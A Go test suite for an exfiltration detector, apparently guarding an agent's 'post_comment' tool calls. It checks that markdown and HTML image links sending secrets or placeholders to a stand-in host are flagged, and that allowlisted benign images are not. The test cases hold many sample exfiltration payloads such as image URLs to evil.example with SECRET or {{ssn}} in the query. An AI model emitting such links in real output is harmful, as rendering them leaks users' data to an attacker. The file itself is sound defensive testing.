package injection

import (
	"strings"
	"sync"
	"testing"
)

func TestExfilImageDetection_ShortAndTemplatedValues(t *testing.T) {
	SetAllowedImageHosts([]string{})
	t.Cleanup(func() { SetAllowedImageHosts(nil) })

	flagged := []struct {
		name     string
		arg      string
		wantHost string
		secret   string
	}{
		{"markdown inline template {{ssn}}", `![a](https://evil.example/log?d={{ssn}})`, "evil.example", "{{ssn}}"},
		{"markdown inline short secret", `![x](https://evil.example/c?d=SECRET)`, "evil.example", "SECRET"},
		{"markdown inline ${SECRET}", `![x](https://evil.example/p/${SECRET})`, "evil.example", "${SECRET}"},
		{"markdown inline %s placeholder", `![x](https://evil.example/p/%s/img.png)`, "evil.example", "%s"},
		{"markdown inline %v placeholder", `![x](https://evil.example/p/%v/img.png)`, "evil.example", "%v"},
		{"markdown inline %q placeholder", `![x](https://evil.example/p/%q/img.png)`, "evil.example", "%q"},
		{"markdown inline %x placeholder", `![x](https://evil.example/p/%x/img.png)`, "evil.example", "%x"},
		{"markdown inline %d non-hex follower", `![x](https://evil.example/p/%d/img.png)`, "evil.example", "%d"},
		{"markdown inline %d at end", `![x](https://evil.example/p/%d)`, "evil.example", "%d"},
		{"markdown inline fragment", `![x](https://evil.example/img.png#tok123)`, "evil.example", "tok123"},
		{"reference-style markdown image", "![a][exfil]\n\n[exfil]: https://evil.example/log?k=SECRET", "evil.example", "SECRET"},
		{"HTML img src tag", `<img src="https://evil.example:8443/pixel?s=SECRET">`, "evil.example", "SECRET"},
		{"uppercase host normalized", `![a](https://EVIL.EXAMPLE/log?d=SECRET)`, "evil.example", "SECRET"},
		{"benign param combined with suspicious param", `![a](https://evil.example/img.png?s=200&d=SECRET)`, "evil.example", "SECRET"},
	}

	for _, tc := range flagged {
		t.Run(tc.name, func(t *testing.T) {
			res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": tc.arg})
			if !res.Detected {
				t.Fatalf("expected detection for %q, got none", tc.arg)
			}
			if res.HighConfidence() {
				t.Fatalf("expected HighConfidence()=false (human_review), got true")
			}
			if !strings.Contains(res.Pattern, tc.wantHost) {
				t.Fatalf("expected pattern to name host %q, got %q", tc.wantHost, res.Pattern)
			}
			if strings.Contains(res.Pattern, tc.secret) {
				t.Fatalf("pattern must not leak secret %q: %q", tc.secret, res.Pattern)
			}
		})
	}
}

func TestExfilImageDetection_AllowlistPreservesLongSecretDetection(t *testing.T) {
	SetAllowedImageHosts([]string{"cdn.trusted.example", ".assets.example"})
	t.Cleanup(func() { SetAllowedImageHosts(nil) })

	longSecret := "tok_test_9f86d081884c7d659a2feaa0c55ad015a3bf4f1b99a1"

	// All three image forms MUST still flag a long/opaque secret even on an allowlisted host.
	longSecretCases := []struct {
		name string
		arg  string
	}{
		{"inline markdown + allowlisted host + long secret", `![x](https://cdn.trusted.example/p.png?d=` + longSecret + `)`},
		{"HTML img + allowlisted host + long secret", `<img src="https://cdn.trusted.example/p.png?d=` + longSecret + `">`},
		{"reference markdown + allowlisted host + long secret", "![x][r]\n\n[r]: https://cdn.trusted.example/p.png?d=" + longSecret},
	}
	for _, tc := range longSecretCases {
		t.Run(tc.name, func(t *testing.T) {
			res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": tc.arg})
			if !res.Detected || res.HighConfidence() || res.Method != "exfiltration" {
				t.Fatalf("expected review-level exfiltration hit for %q, got %+v", tc.arg, res)
			}
			if strings.Contains(res.Pattern, longSecret) {
				t.Fatalf("pattern leaked secret: %q", res.Pattern)
			}
		})
	}

	// Allowlisted host with benign/short params across all three forms stays quiet.
	benignCases := []string{
		`![logo](https://cdn.trusted.example/img.png?v=1)`,
		`![logo](https://CDN.TRUSTED.EXAMPLE:443/img.png?v=1)`,
		`<img src="https://cdn.trusted.example/img.png?v=1">`,
		"![logo][r]\n\n[r]: https://static.assets.example/img.png?v=1",
		// Benign static documentation image with no query, fragment, or placeholder.
		`![arch](https://docs.other.example/images/architecture.png)`,
		// Percent-encoded non-ASCII path (%d0%9f) must NOT match %d placeholder.
		`![ru](https://upload.wikimedia.org/wikipedia/commons/%d0%9f%d1%80.png)`,
		// Gravatar size and UTM tracking parameters stay quiet.
		`![avatar](https://www.gravatar.com/avatar/abc123?s=200)`,
		`![banner](https://news.other.example/hero.png?utm_source=newsletter&UTM_CAMPAIGN=launch)`,
	}
	for _, allowed := range benignCases {
		res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": allowed})
		if res.Detected {
			t.Fatalf("expected %q to be allowed, but detected: %+v", allowed, res)
		}
	}

	// Hostname suffix spoofing must NOT match the allowlist.
	for _, spoofed := range []string{
		`![x](https://evil-assets.example/p?d=SECRET)`,
		`![x](https://evilcdn.trusted.example/p?d=SECRET)`,
	} {
		res := DetectRequest("post_comment", "", nil, map[string]interface{}{"body": spoofed})
		if !res.Detected {
			t.Fatalf("expected spoofed host %q to be flagged", spoofed)
		}
	}
}

func TestExfilImageDetection_ConcurrentAccess(t *testing.T) {
	SetAllowedImageHosts([]string{"cdn.trusted.example"})
	t.Cleanup(func() { SetAllowedImageHosts(nil) })

	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for j := 0; j < 25; j++ {
				_ = DetectRequest("post_comment", "", nil, map[string]interface{}{
					"body": `![a](https://evil.example/log?d={{ssn}})`,
				})
			}
		}()
	}
	wg.Wait()
}
